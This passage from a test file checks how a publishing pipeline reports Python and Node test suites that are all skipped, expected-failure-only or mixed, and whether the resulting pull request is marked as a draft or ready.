    expect(pull.body).toContain('2 tests: 2 TODO');
  }, 180_000);

  it('an all-skipped python suite is a draft', async () => {
    const { rep } = await publish(
      'py-skipped',
      { 'test_a.py': PY_SKIP },
      'python_unittest',
      ids.hosted!,
    );
    expect(rep).toMatchObject({
      outcome: 'all_skipped',
      passed: false,
      exitCode: 0,
      tests: 2,
      passing: 0,
      skipped: 2,
      expectedFailures: 0,
      todo: null,
    });
  }, 180_000);

  it('an expected-failure-only python suite is a draft', async () => {
    const { rep, pull } = await publish(
      'py-xfail',
      { 'test_a.py': PY_XFAIL },
      'python_unittest',
      ids.hosted!,
    );
    expect(rep).toMatchObject({
      outcome: 'all_skipped',
      passed: false,
      tests: 1,
      passing: 0,
      expectedFailures: 1,
    });
    expect(pull.body).toContain('1 test: 1 expected failure');
  }, 180_000);

  it('one pass and one skip opens a ready pull request (hosted python, pooled node)', async () => {
    const py = await publish('py-mixed', { 'test_a.py': PY_MIXED }, 'python_unittest', ids.hosted!);
    expect(py.rep).toMatchObject({ outcome: 'passed', passed: true, passing: 1, skipped: 1 });
    expect(py.pull.title).not.toContain('(');
    expect(py.pull.body).toContain('passed (2 tests: 1 passed, 1 skipped)');
    const node = await publish(
      'node-mixed',
      { 'a.test.mjs': NODE_MIXED },
      'node_test',
      ids.pooled!,
    );
    expect(node.rep).toMatchObject({ outcome: 'passed', passed: true, passing: 1, skipped: 1 });
  }, 360_000);
});
